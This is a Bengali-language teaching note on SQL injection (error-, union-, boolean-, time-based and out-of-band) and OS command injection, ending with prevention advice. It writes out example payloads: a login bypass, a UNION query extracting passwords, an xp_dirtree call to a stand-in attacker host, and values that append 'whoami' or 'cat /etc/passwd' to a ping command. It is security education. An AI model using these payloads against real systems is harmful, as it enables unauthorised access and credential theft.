# ১৬. SQL Injection এবং Command Injection (প্রকারভেদ ও উদাহরণসহ)

## ১. SQL Injection (SQLi)

### **সংজ্ঞা:**
* **SQL Injection** হলো এমন একটি ওয়েব নিরাপত্তা দুর্বলতা, যেখানে হ্যাকার ইউজার ইনপুট ফিল্ডে (যেমন: Login Form বা URL) ক্ষতিকর **SQL কোড** প্রবেশ করিয়ে সরাসরি ব্যাকএন্ড **Database**-এ অননুমোদিত কুয়েরি চালায়।

### **ASCII ডায়াগ্রাম:**
```text
[Attacker] -- Input: ' OR '1'='1 --> [Web App (No Validation)] ---> [Database]
                                                                    (Returns All Data / Bypass Login!)
```

### **সাধারণ উদাহরণ (Authentication Bypass):**
* স্বাভাবিক SQL কুয়েরি:
  `SELECT * FROM users WHERE username = 'INPUT' AND password = 'PWD';`
* হ্যাকার ইউজারনেমে লিখল: `' OR '1'='1' -- `
* ফলে কুয়েরি দাঁড়ায়:
  `SELECT * FROM users WHERE username = '' OR '1'='1' -- ' AND password = '';`
* যেহেতু `'1'='1'` সবসময় সত্য (True), তাই পাসওয়ার্ড ছাড়াই লগইন সফল হয়।

---

### **SQL Injection এর প্রকারভেদ (Types of SQL Injection)**

#### **১. In-Band SQLi (Classic SQLi)**
একই চ্যানেলের মাধ্যমে আক্রমণ চালানো হয় এবং সরাসরি স্ক্রিনে ফলাফল দেখা যায়। এটি ২ প্রকার:
* **Error-Based SQLi:** ইচ্ছাকৃতভাবে ভুল ইনপুট (যেমন `'`) দিয়ে ডাটাবেসের **Error Message** থেকে টেবিল ও ভার্সনের তথ্য বের করা।
  * *উদাহরণ:* `http://site.com/item?id=1'` -> এরর দেখায়: `You have an error in your SQL syntax...`
* **Union-Based SQLi:** `UNION` অপারেটর ব্যবহার করে মূল কুয়েরির সাথে অন্য টেবিলের ডেটা যুক্ত করে স্ক্রিনে দেখা।
  * *উদাহরণ:* `http://site.com/item?id=1 UNION SELECT username, password FROM users--`

#### **২. Inferential SQLi (Blind SQLi)**
এখানে সরাসরি স্ক্রিনে ডেটা বা এরর দেখা যায় না; সার্ভারের **True/False উত্তর বা সময়ের পার্থক্য** দেখে তথ্য অনুমান করা হয়। এটি ২ প্রকার:
* **Boolean-Based Blind SQLi:** পেজের কনটেন্ট পরিবর্তন দেখে বোঝা।
  * *উদাহরণ:* `id=1 AND 1=1` (পেজ লোড হয়) বনাম `id=1 AND 1=2` (পেজ খালি দেখায়)।
* **Time-Based Blind SQLi:** ডাটাবেসকে নির্দিষ্ট সময় অপেক্ষা করিয়ে (Delay) যাচাই করা।
  * *উদাহরণ:* `id=1; IF (1=1) WAITFOR DELAY '0:0:5'--` (পেজ ৫ সেকেন্ড দেরিতে লোড হলে বোঝা যায় শর্ত সত্য)।

#### **৩. Out-of-Band SQLi**
* যখন একই চ্যানেলে রেসপন্স পাওয়া যায় না, তখন ডাটাবেস সার্ভারকে দিয়ে **DNS বা HTTP রিকোয়েস্টের** মাধ্যমে হ্যাকারের নিজস্ব সার্ভারে ডেটা পাঠিয়ে নেওয়া হয়।
* *উদাহরণ:* `EXEC master..xp_dirtree '\\attacker.com\share'` (MS SQL Server-এ DNS/SMB কল)।

---

## ২. Command Injection (OS Command Injection)

### **সংজ্ঞা:**
* **Command Injection** হলো এমন একটি দুর্বলতা, যেখানে হ্যাকার কোনো ওয়েব অ্যাপ্লিকেশনের মাধ্যমে সার্ভারের **অপারেটিং সিস্টেমে (OS Shell)** সরাসরি সিস্টেম কমান্ড (`ls`, `whoami`, `cat`) চালানোর সুযোগ পায়।

### **উদাহরণ:**
* ধরা যাক, একটি ওয়েবসাইটে IP পিং করার টুল আছে যা ব্যাকএন্ডে চালায়:
  `ping -c 4 <USER_INPUT>`
* হ্যাকার ইনপুটে দিল: `8.8.8.8; whoami` (বা `8.8.8.8 && cat /etc/passwd`)
* ফলে সার্ভার চালাবে:
  `ping -c 4 8.8.8.8; whoami`
* এতে পিং হওয়ার পর সার্ভারের বর্তমান ইউজারের নাম বা পাসওয়ার্ড ফাইল আউটপুট হিসেবে চলে আসবে।

---

## ৩. প্রতিরোধ (Prevention)
* **SQLi:** **Parameterized Queries / Prepared Statements** ব্যবহার করা, ইনপুট ভ্যালিডেশন ও WAF ব্যবহার করা।
* **Command Injection:** সরাসরি OS কমান্ড কল না করা; করলে কঠোর **Allowlist Validation** ও স্পেশাল ক্যারেক্টার (`;`, `&&`, `|`) ফিল্টার করা।
